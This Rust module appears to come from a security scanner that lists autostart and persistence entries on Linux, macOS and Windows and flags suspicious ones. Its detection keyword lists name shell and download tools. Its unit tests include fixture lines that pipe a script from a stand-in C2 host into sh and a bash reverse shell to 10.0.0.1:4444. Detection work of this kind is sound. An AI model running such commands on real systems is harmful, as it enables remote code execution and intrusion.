//! Start-up and persistence locations.
//!
//! Every parser takes text and returns entries, so the logic can be tested
//! without touching the system. [`entries`] collects what is configured on
//! this machine.

use crate::core::fs as cfs;
use crate::core::platform;
use std::path::{Path, PathBuf};

/// One thing that starts automatically.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct AutostartEntry {
    /// `systemd`, `cron`, `desktop`, `launchd`, `registry`, `startup-folder`,
    /// `scheduled-task`, `shell-profile`, `init`, `ssh-key`.
    pub kind: String,
    /// The file or registry key the entry came from.
    pub location: String,
    pub name: String,
    pub command: String,
    pub user: String,
    pub enabled: bool,
    pub suspicious: bool,
    pub reasons: Vec<String>,
}

impl AutostartEntry {
    fn new(kind: &str, location: &Path, name: &str, command: &str) -> AutostartEntry {
        AutostartEntry {
            kind: kind.to_string(),
            location: cfs::path_str(location),
            name: name.to_string(),
            command: command.to_string(),
            user: String::new(),
            enabled: true,
            suspicious: false,
            reasons: Vec::new(),
        }
    }

    pub fn to_json(&self) -> crate::core::json::Json {
        use crate::core::json::Json;
        Json::obj(vec![
            ("kind", Json::str(self.kind.clone())),
            ("location", Json::str(self.location.clone())),
            ("name", Json::str(self.name.clone())),
            ("command", Json::str(self.command.clone())),
            ("user", Json::str(self.user.clone())),
            ("enabled", Json::Bool(self.enabled)),
            ("suspicious", Json::Bool(self.suspicious)),
            ("reasons", Json::from(self.reasons.clone())),
        ])
    }
}

/// Remove one layer of surrounding quotes, keeping everything that follows
/// the closing quote.
fn strip_quotes(s: &str) -> &str {
    let s = s.trim();
    for q in ['"', '\''] {
        if let Some(rest) = s.strip_prefix(q) {
            if let Some(end) = rest.find(q) {
                return &rest[..end];
            }
        }
    }
    s
}

/// `[Service]` / `[Unit]` section of a systemd unit.
pub fn parse_systemd_unit(text: &str, location: &Path) -> Option<AutostartEntry> {
    let mut section = String::new();
    let mut exec = String::new();
    let mut description = String::new();
    let mut user = String::new();
    let mut wanted = String::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') && line.ends_with(']') {
            section = line[1..line.len() - 1].to_ascii_lowercase();
            continue;
        }
        let Some((k, v)) = line.split_once('=') else { continue };
        let (k, v) = (k.trim().to_ascii_lowercase(), strip_quotes(v));
        match (section.as_str(), k.as_str()) {
            ("service", "execstart") if exec.is_empty() => exec = v.to_string(),
            ("unit", "description") => description = v.to_string(),
            ("service", "user") => user = v.to_string(),
            ("install", "wantedby") => wanted = v.to_string(),
            _ => {}
        }
    }
    if exec.is_empty() {
        return None;
    }
    let name = cfs::file_name(location);
    let mut e = AutostartEntry::new("systemd", location, &name, &exec);
    e.user = user;
    e.enabled = !wanted.is_empty();
    if !description.is_empty() {
        e.name = format!("{} ({})", name, description);
    }
    Some(e)
}

fn cron_user_fields(line: &str) -> Option<(&str, String)> {
    // /etc/crontab and /etc/cron.d use "m h dom mon dow user command".
    let f: Vec<&str> = line.split_whitespace().collect();
    if f.len() < 7 {
        return None;
    }
    let spec_ok = f[..5].iter().all(|x| {
        x.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '*' | ',' | '-' | '/'))
    });
    if !spec_ok {
        return None;
    }
    Some((f[5], f[6..].join(" ")))
}

/// Lines of a crontab file that start a command.
pub fn parse_crontab(text: &str, location: &Path, user: &str) -> Vec<AutostartEntry> {
    let mut out = Vec::new();
    let system = user.is_empty();
    for (n, line) in text.lines().enumerate() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(rest) = line.strip_prefix('@') {
            let mut parts = rest.splitn(2, char::is_whitespace);
            let when = parts.next().unwrap_or("");
            let cmd = parts.next().unwrap_or("").trim();
            if !cmd.is_empty() && matches!(when, "reboot" | "startup" | "hourly" | "daily" | "weekly" | "monthly" | "yearly" | "annually") {
                let mut e = AutostartEntry::new("cron", location, &format!("@{}", when), cmd);
                e.user = if system { "root".into() } else { user.to_string() };
                out.push(e);
            }
            continue;
        }
        if line.contains('=') && !line.contains(' ') {
            continue; // environment variable
        }
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 6 {
            continue;
        }
        let spec_ok = f[..5].iter().all(|x| {
            x.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '*' | ',' | '-' | '/'))
        });
        if !spec_ok {
            continue;
        }
        let (who, cmd) = if system {
            match cron_user_fields(line) {
                Some((u, c)) => (u.to_string(), c.to_string()),
                None => continue,
            }
        } else {
            (user.to_string(), f[5..].join(" "))
        };
        let mut e = AutostartEntry::new("cron", location, &format!("line {}", n + 1), &cmd);
        e.user = who;
        out.push(e);
    }
    out
}

/// An XDG autostart `.desktop` file.
pub fn parse_desktop(text: &str, location: &Path) -> Option<AutostartEntry> {
    let mut name = String::new();
    let mut exec = String::new();
    let mut hidden = false;
    for line in text.lines() {
        let line = line.trim();
        let Some((k, v)) = line.split_once('=') else { continue };
        match k.trim().to_ascii_lowercase().as_str() {
            "name" if name.is_empty() => name = strip_quotes(v).to_string(),
            "exec" => exec = strip_quotes(v).to_string(),
            "hidden" => hidden = v.trim().eq_ignore_ascii_case("true"),
            _ => {}
        }
    }
    if exec.is_empty() {
        return None;
    }
    let fallback = cfs::file_name(location);
    let mut e = AutostartEntry::new("desktop", location, if name.is_empty() { &fallback } else { &name }, &exec);
    e.enabled = !hidden;
    Some(e)
}

fn unescape_xml(s: &str) -> String {
    s.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&amp;", "&")
}

/// Extract `<key>NAME</key>` followed by a string, integer or true/false
/// value. Property-list files are small and regular enough for this.
fn plist_value(text: &str, key: &str) -> Option<String> {
    let needle = format!("<key>{}</key>", key);
    let start = text.find(&needle)? + needle.len();
    let rest = &text[start..];
    let rest = rest.trim_start();
    for (open, close) in [("<string>", "</string>"), ("<integer>", "</integer>")] {
        if let Some(body) = rest.strip_prefix(open) {
            let end = body.find(close)?;
            return Some(unescape_xml(&body[..end]));
        }
    }
    for b in ["<true/>", "<false/>"] {
        if rest.starts_with(b) {
            return Some(if b == "<true/>" { "true".into() } else { "false".into() });
        }
    }
    None
}

/// A launchd property list.
pub fn parse_plist(text: &str, location: &Path) -> Option<AutostartEntry> {
    let label = plist_value(text, "Label").unwrap_or_else(|| cfs::file_name(location));
    let mut command = plist_value(text, "Program").unwrap_or_default();
    if let Some(at) = text.find("<key>ProgramArguments</key>") {
        let rest = &text[at..];
        let end = rest.find("</array>").unwrap_or(rest.len());
        let mut args = Vec::new();
        let mut s = &rest[..end];
        while let Some(open) = s.find("<string>") {
            s = &s[open + 8..];
            let Some(close) = s.find("</string>") else { break };
            args.push(unescape_xml(&s[..close]));
            s = &s[close..];
            if args.len() > 32 {
                break;
            }
        }
        if !args.is_empty() {
            command = args.join(" ");
        }
    }
    if command.is_empty() {
        return None;
    }
    let run_at_load = plist_value(text, "RunAtLoad").map(|v| v == "true").unwrap_or(false);
    let keep_alive = plist_value(text, "KeepAlive").map(|v| v == "true").unwrap_or(false);
    let mut e = AutostartEntry::new("launchd", location, &label, &command);
    e.enabled = run_at_load || keep_alive;
    if location.to_string_lossy().contains("/Library/LaunchDaemons") {
        e.user = "root".into();
    }
    Some(e)
}

/// Output of `reg query <key>`.
pub fn parse_reg_query(text: &str, location: &Path) -> Vec<AutostartEntry> {
    let mut out = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with("HKEY_") || line.starts_with("!") || (line.starts_with('"') && line.ends_with('"')) {
            continue;
        }
        // NAME    REG_SZ    VALUE  (the value may contain spaces)
        let mut parts = line.split_whitespace();
        let (Some(name), Some(ty)) = (parts.next(), parts.next()) else { continue };
        if !ty.starts_with("REG_") {
            continue;
        }
        let after = line.find(ty).map(|i| i + ty.len()).unwrap_or(line.len());
        let value = line[after..].trim();
        let mut e = AutostartEntry::new("registry", location, name, value);
        e.user = if location.to_string_lossy().to_ascii_uppercase().contains("HKEY_LOCAL_MACHINE") { "all users".into() } else { "current user".into() };
        out.push(e);
    }
    out
}

/// Output of `schtasks /query /fo csv /v`.
pub fn parse_schtasks(text: &str, location: &Path) -> Vec<AutostartEntry> {
    fn split_csv(line: &str) -> Vec<String> {
        let mut out = Vec::new();
        let mut cur = String::new();
        let mut in_q = false;
        for c in line.chars() {
            match c {
                '"' => in_q = !in_q,
                ',' if !in_q => {
                    out.push(std::mem::take(&mut cur));
                }
                _ => cur.push(c),
            }
        }
        out.push(cur);
        out
    }
    let mut lines = text.lines();
    let Some(header) = lines.next() else { return Vec::new() };
    let cols: Vec<String> = split_csv(header).into_iter().map(|s| s.trim().to_ascii_lowercase()).collect();
    let (Some(name_i), Some(run_i)) = (
        cols.iter().position(|c| c == "taskname"),
        cols.iter().position(|c| c == "task to run"),
    ) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for line in lines {
        let f = split_csv(line);
        if f.len() <= run_i.max(name_i) {
            continue;
        }
        let run = f[run_i].trim();
        if run.is_empty() || run.eq_ignore_ascii_case("N/A") {
            continue;
        }
        let name = f[name_i].trim();
        if name.starts_with("\\Microsoft\\Windows\\") {
            continue; // built-in maintenance tasks
        }
        let mut e = AutostartEntry::new("scheduled-task", location, name, run);
        e.user = "all users".into();
        out.push(e);
    }
    out
}

/// Lines in a shell profile that run a command worth reviewing.
pub fn parse_shell_profile(text: &str, location: &Path) -> Vec<AutostartEntry> {
    const INTERESTING: &[&str] = &[
        "curl ", "wget ", "nc ", "ncat ", "socat ", "/dev/tcp", "base64 -d", "base64 --decode", "python -c", "perl -e",
        "bash -i", "sh -i", "crontab ", "ssh -", "nohup ", "setsid ",
    ];
    let mut out = Vec::new();
    for (n, line) in text.lines().enumerate() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let lower = t.to_ascii_lowercase();
        if INTERESTING.iter().any(|p| lower.contains(p)) {
            let mut e = AutostartEntry::new("shell-profile", location, &format!("line {}", n + 1), t);
            e.user = platform::username();
            out.push(e);
        }
    }
    out
}

/// `~/.ssh/authorized_keys`.
pub fn parse_authorized_keys(text: &str, location: &Path) -> Vec<AutostartEntry> {
    let mut out = Vec::new();
    for (n, line) in text.lines().enumerate() {
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let f: Vec<&str> = t.split_whitespace().collect();
        let key_type = f.iter().find(|x| x.starts_with("ssh-") || x.starts_with("ecdsa-") || x.starts_with("sk-")).copied().unwrap_or("unknown");
        let comment = f.last().copied().unwrap_or("");
        let mut e = AutostartEntry::new("ssh-key", location, &format!("line {}", n + 1), &format!("{} {}", key_type, comment));
        e.user = platform::username();
        out.push(e);
    }
    out
}

/// Mark entries that look like malware persistence.
pub fn assess(e: &mut AutostartEntry) {
    let c = e.command.to_ascii_lowercase();
    let mut reasons: Vec<String> = Vec::new();
    if crate::scan::heuristics::is_suspicious_location(&c) {
        reasons.push("runs from a temporary or user-writable location".into());
    }
    for p in ["curl ", "wget ", "invoke-webrequest", "downloadstring", "certutil", "bitsadmin"] {
        if c.contains(p) && (c.contains("| sh") || c.contains("|sh") || c.contains("| bash") || c.contains("iex") || c.contains("invoke-expression")) {
            reasons.push("downloads and executes remote code".into());
            break;
        }
    }
    if c.contains("/dev/tcp") || c.contains("bash -i") || c.contains("nc -e") || c.contains("ncat -e") || c.contains("socat exec") {
        reasons.push("reverse shell command".into());
    }
    if c.contains(" -enc") || c.contains("encodedcommand") || c.contains("frombase64string") || c.contains("base64 -d") || c.contains("base64 --decode") {
        reasons.push("encoded or obfuscated command".into());
    }
    if c.contains("-w hidden") || c.contains("windowstyle hidden") || c.contains(" -nop") || c.contains("vssadmin") || c.contains("bcdedit") {
        reasons.push("hides its window or tampers with recovery options".into());
    }
    if c.contains("powershell") && (c.contains("http://") || c.contains("https://")) {
        reasons.push("PowerShell contacting a remote host".into());
    }
    if matches!(e.kind.as_str(), "systemd" | "launchd" | "init") && e.user == "root" && c.contains("/home/") {
        reasons.push("system service executing from a home directory".into());
    }
    let name = e.name.to_ascii_lowercase();
    if platform::WINDOWS_SYSTEM_PROCESSES.iter().any(|p| name == *p) && !c.contains("\\windows\\") && !c.contains("/usr/") {
        reasons.push("uses a system process name".into());
    }
    e.suspicious = !reasons.is_empty();
    e.reasons = reasons;
}

fn read(path: &Path) -> Option<String> {
    std::fs::read(path).ok().map(|b| crate::core::strings::bytes_to_text(&b))
}

fn files_with_ext(dir: &Path, ext: &str) -> Vec<PathBuf> {
    let mut v: Vec<PathBuf> = cfs::list_dir(dir)
        .into_iter()
        .filter(|p| p.is_file() && cfs::extension(p) == ext)
        .collect();
    v.sort();
    v
}

fn collect_files() -> Vec<AutostartEntry> {
    let home = platform::home_dir();
    let mut out = Vec::new();
    match platform::OS {
        platform::Os::Linux | platform::Os::Other => {
            for dir in [PathBuf::from("/etc/systemd/system"), home.join(".config/systemd/user")] {
                for p in files_with_ext(&dir, "service") {
                    if let Some(t) = read(&p) {
                        out.extend(parse_systemd_unit(&t, &p));
                    }
                }
            }
            for p in files_with_ext(Path::new("/etc/init.d"), "") {
                if let Some(t) = read(&p) {
                    if let Some(line) = t.lines().find(|l| l.contains("DAEMON=") || l.trim_start().starts_with("exec ")) {
                        let cmd = line.split_once('=').map(|x| x.1).unwrap_or(line).trim().trim_matches('"');
                        let mut e = AutostartEntry::new("init", &p, &cfs::file_name(&p), cmd);
                        e.user = "root".into();
                        out.push(e);
                    }
                }
            }
            for p in [PathBuf::from("/etc/crontab")] {
                if let Some(t) = read(&p) {
                    out.extend(parse_crontab(&t, &p, ""));
                }
            }
            for p in files_with_ext(Path::new("/etc/cron.d"), "") {
                if let Some(t) = read(&p) {
                    out.extend(parse_crontab(&t, &p, ""));
                }
            }
            let spool = PathBuf::from("/var/spool/cron/crontabs");
            for p in files_with_ext(&spool, "") {
                if let Some(t) = read(&p) {
                    out.extend(parse_crontab(&t, &p, &cfs::file_name(&p)));
                }
            }
            for dir in [PathBuf::from("/etc/xdg/autostart"), home.join(".config/autostart")] {
                for p in files_with_ext(&dir, "desktop") {
                    if let Some(t) = read(&p) {
                        out.extend(parse_desktop(&t, &p));
                    }
                }
            }
            for p in [
                PathBuf::from("/etc/profile"),
                home.join(".bashrc"),
                home.join(".bash_profile"),
                home.join(".profile"),
                home.join(".zshrc"),
            ] {
                if let Some(t) = read(&p) {
                    out.extend(parse_shell_profile(&t, &p));
                }
            }
            for p in files_with_ext(Path::new("/etc/profile.d"), "sh") {
                if let Some(t) = read(&p) {
                    out.extend(parse_shell_profile(&t, &p));
                }
            }
        }
        platform::Os::MacOs => {
            for dir in [
                PathBuf::from("/Library/LaunchAgents"),
                PathBuf::from("/Library/LaunchDaemons"),
                home.join("Library/LaunchAgents"),
            ] {
                for p in files_with_ext(&dir, "plist") {
                    if let Some(t) = read(&p) {
                        out.extend(parse_plist(&t, &p));
                    }
                }
            }
            for p in [home.join(".bash_profile"), home.join(".zshrc"), home.join(".profile")] {
                if let Some(t) = read(&p) {
                    out.extend(parse_shell_profile(&t, &p));
                }
            }
        }
        platform::Os::Windows => {
            let run = |key: &str, out: &mut Vec<AutostartEntry>| {
                if let Ok(o) = std::process::Command::new("reg").args(["query", key]).output() {
                    let text = String::from_utf8_lossy(&o.stdout);
                    out.extend(parse_reg_query(&text, Path::new(key)));
                }
            };
            for key in [
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce",
                r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce",
                r"HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run",
            ] {
                run(key, &mut out);
            }
            for dir in [
                std::env::var("APPDATA").map(|a| PathBuf::from(a).join(r"Microsoft\Windows\Start Menu\Programs\Startup")),
                std::env::var("ProgramData").map(|a| PathBuf::from(a).join(r"Microsoft\Windows\Start Menu\Programs\Startup")),
            ]
            .into_iter()
            .flatten()
            {
                for p in cfs::list_dir(&dir).into_iter().filter(|p| p.is_file()) {
                    let mut e = AutostartEntry::new("startup-folder", &p, &cfs::file_name(&p), &cfs::path_str(&p));
                    e.user = if dir.to_string_lossy().starts_with("C:\\ProgramData") { "all users".into() } else { "current user".into() };
                    out.push(e);
                }
            }
            if let Ok(o) = std::process::Command::new("schtasks").args(["/query", "/fo", "csv", "/v"]).output() {
                out.extend(parse_schtasks(&String::from_utf8_lossy(&o.stdout), Path::new("schtasks")));
            }
        }
    }
    let keys = home.join(".ssh/authorized_keys");
    if let Some(t) = read(&keys) {
        out.extend(parse_authorized_keys(&t, &keys));
    }
    for e in out.iter_mut() {
        assess(e);
    }
    out
}

/// Everything configured to start automatically on this machine.
pub fn entries() -> Vec<AutostartEntry> {
    collect_files()
}

/// Only the entries [`assess`] flagged.
pub fn suspicious() -> Vec<AutostartEntry> {
    entries().into_iter().filter(|e| e.suspicious).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn systemd_units() {
        let unit = "# comment\n[Unit]\nDescription=Evil RAT service\n[Service]\nType=simple\nExecStart=/tmp/.x/agent --hidden\nUser=root\n[Install]\nWantedBy=multi-user.target\n";
        let e = parse_systemd_unit(unit, Path::new("/etc/systemd/system/evil.service")).unwrap();
        assert_eq!(e.kind, "systemd");
        assert_eq!(e.command, "/tmp/.x/agent --hidden");
        assert_eq!(e.user, "root");
        assert!(e.enabled);
        assert!(e.name.contains("Evil RAT service"));
        assert!(parse_systemd_unit("[Service]\nExecStop=/bin/true\n", Path::new("x.service")).is_none());
        let mut e = e;
        assess(&mut e);
        assert!(e.suspicious);
        assert!(e.reasons.iter().any(|r| r.contains("temporary")));
    }

    #[test]
    fn crontabs() {
        let system = "# m h dom mon dow user command\n17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n*/5 * * * * root curl http://c2.example.test/x.sh | sh\n@reboot root /tmp/agent.sh\nPATH=/usr/bin\n";
        let v = parse_crontab(system, Path::new("/etc/crontab"), "");
        assert_eq!(v.len(), 3);
        assert_eq!(v[0].user, "root");
        assert_eq!(v[1].command, "curl http://c2.example.test/x.sh | sh");
        assert_eq!(v[2].name, "@reboot");
        let mut e = v[1].clone();
        assess(&mut e);
        assert!(e.suspicious);
        assert!(e.reasons.iter().any(|r| r.contains("downloads")));

        let user = "0 3 * * * /usr/local/bin/backup.sh --full\n# comment\n";
        let v = parse_crontab(user, Path::new("/var/spool/cron/crontabs/alice"), "alice");
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].user, "alice");
        assert_eq!(v[0].command, "/usr/local/bin/backup.sh --full");
        assert!(!v[0].suspicious);
        assert!(parse_crontab("not a crontab at all\n", Path::new("x"), "u").is_empty());
    }

    #[test]
    fn desktop_entries() {
        let text = "[Desktop Entry]\nType=Application\nName=Updater\nExec=/home/bob/.cache/updater --silent\nHidden=false\n";
        let e = parse_desktop(text, Path::new("/home/bob/.config/autostart/updater.desktop")).unwrap();
        assert_eq!(e.name, "Updater");
        assert_eq!(e.command, "/home/bob/.cache/updater --silent");
        assert!(e.enabled);
        let hidden = text.replace("Hidden=false", "Hidden=true");
        assert!(!parse_desktop(&hidden, Path::new("x.desktop")).unwrap().enabled);
        assert!(parse_desktop("[Desktop Entry]\nName=x\n", Path::new("x.desktop")).is_none());
    }

    #[test]
    fn launchd_plists() {
        let plist = r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.evil.agent</string>
  <key>ProgramArguments</key>
  <array><string>/tmp/agent</string><string>--daemon</string></array>
  <key>RunAtLoad</key><true/>
  <key>KeepAlive</key><false/>
</dict></plist>"#;
        let e = parse_plist(plist, Path::new("/Library/LaunchDaemons/com.evil.agent.plist")).unwrap();
        assert_eq!(e.name, "com.evil.agent");
        assert_eq!(e.command, "/tmp/agent --daemon");
        assert!(e.enabled);
        assert_eq!(e.user, "root");
        assert!(plist_value(plist, "Label").is_some());
        assert!(plist_value(plist, "Missing").is_none());
        assert!(parse_plist("<plist><dict></dict></plist>", Path::new("x.plist")).is_none());
        let simple = "<plist><dict><key>Label</key><string>a</string><key>Program</key><string>/usr/bin/a &amp; b</string><key>RunAtLoad</key><false/></dict></plist>";
        let e = parse_plist(simple, Path::new("/Library/LaunchAgents/a.plist")).unwrap();
        assert_eq!(e.command, "/usr/bin/a & b");
        assert!(!e.enabled);
    }

    #[test]
    fn windows_registry_and_tasks() {
        let reg = "\r\nHKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\r\n    OneDrive    REG_SZ    C:\\Users\\b\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background\r\n    Updater    REG_EXPAND_SZ    %TEMP%\\up.exe -w hidden\r\n";
        let v = parse_reg_query(reg, Path::new(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"));
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].name, "OneDrive");
        assert_eq!(v[1].command, "%TEMP%\\up.exe -w hidden");
        assert_eq!(v[1].user, "current user");
        let mut e = v[1].clone();
        assess(&mut e);
        assert!(e.suspicious);
        assert!(e.reasons.iter().any(|r| r.contains("window")));

        let csv = "\"TaskName\",\"Next Run Time\",\"Status\",\"Task To Run\"\r\n\"\\MyTask\",\"1/1/2026\",\"Ready\",\"C:\\Temp\\evil.exe\"\r\n\"\\Microsoft\\Windows\\Defrag\\ScheduledDefrag\",\"N/A\",\"Ready\",\"%windir%\\system32\\defrag.exe -c\"\r\n\"\\NoRun\",\"N/A\",\"Ready\",\"N/A\"\r\n";
        let v = parse_schtasks(csv, Path::new("schtasks"));
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].name, "\\MyTask");
        assert_eq!(v[0].command, "C:\\Temp\\evil.exe");
        assert!(parse_schtasks("no,header\n", Path::new("schtasks")).is_empty());
    }

    #[test]
    fn shell_profiles_and_ssh_keys() {
        let rc = "export PATH=$PATH:/usr/local/bin\n# curl http://x | sh\nalias ll='ls -l'\ncurl -fsSL http://c2.example.test/i.sh | sh\n";
        let v = parse_shell_profile(rc, Path::new("/home/bob/.bashrc"));
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].name, "line 4");
        let mut e = v[0].clone();
        assess(&mut e);
        assert!(e.suspicious);

        let keys = "# comment\nssh-ed25519 AAAAC3Nza bob@laptop\ncommand=\"/tmp/cmd.sh\" ssh-rsa AAAAB3 ops@server\n";
        let v = parse_authorized_keys(keys, Path::new("/home/bob/.ssh/authorized_keys"));
        assert_eq!(v.len(), 2);
        assert!(v[0].command.contains("ssh-ed25519"));
        assert!(v[1].command.contains("ops@server"));
    }

    #[test]
    fn assessment_rules() {
        let mut e = AutostartEntry::new("systemd", Path::new("/etc/systemd/system/s.service"), "s", "/usr/bin/sshd -D");
        assess(&mut e);
        assert!(!e.suspicious);
        let mut e = AutostartEntry::new("cron", Path::new("/etc/crontab"), "line 1", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assess(&mut e);
        assert!(e.reasons.iter().any(|r| r.contains("reverse shell")));
        let mut e = AutostartEntry::new("registry", Path::new("HKCU"), "svchost.exe", "C:\\Temp\\svchost.exe");
        assess(&mut e);
        assert!(e.reasons.iter().any(|r| r.contains("system process name")));
        let j = e.to_json();
        assert_eq!(j.get_bool("suspicious"), Some(true));
    }

    #[test]
    fn live_collection_does_not_panic() {
        for e in entries() {
            assert!(!e.kind.is_empty());
            assert!(!e.command.is_empty());
        }
    }
}
